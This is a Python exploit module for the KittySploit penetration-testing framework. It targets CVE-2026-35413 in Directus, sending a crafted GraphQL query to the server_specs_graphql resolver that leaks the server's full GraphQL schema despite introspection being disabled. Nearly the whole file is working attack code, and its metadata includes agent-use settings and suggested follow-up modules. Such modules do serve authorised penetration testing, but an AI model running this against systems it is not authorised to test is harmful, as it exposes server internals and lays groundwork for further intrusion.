#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-35413 — Directus server_specs_graphql SDL disclosure."""

from kittysploit import *
from lib.protocols.http.http_client import Http_client

_QUERY = (
    "/graphql/system?query=%7Bserver_specs_graphql"
    "(scope%3Asystem)%20items%3Aserver_specs_graphql(scope%3Aitems)%7D"
)


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Directus CVE-2026-35413 GraphQL schema leak",
        "description": "Reads full GraphQL SDL via server_specs_graphql resolver.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-35413"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-35413"],
        "tags": ["directus", "graphql", "disclosure", "cve-2026-35413", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/directus_cve_2026_35413_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request(
            "GET",
            _QUERY,
            headers={"Accept": "application/json"},
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("server_specs_graphql query failed")
            return False
        body = r.text or ""
        markers = (
            '"server_specs_graphql":"type Query {',
            "server_specs_graphql(scope: graphql_sdl_scope): String",
            "auth_login(email: String!",
        )
        if not all(m in body for m in markers):
            print_error("GraphQL SDL not disclosed")
            return False
        print_success("Directus GraphQL schema leaked despite introspection off")
        print_status(body[:900])
        self.set_info(severity="medium", cve="CVE-2026-35413")
        return True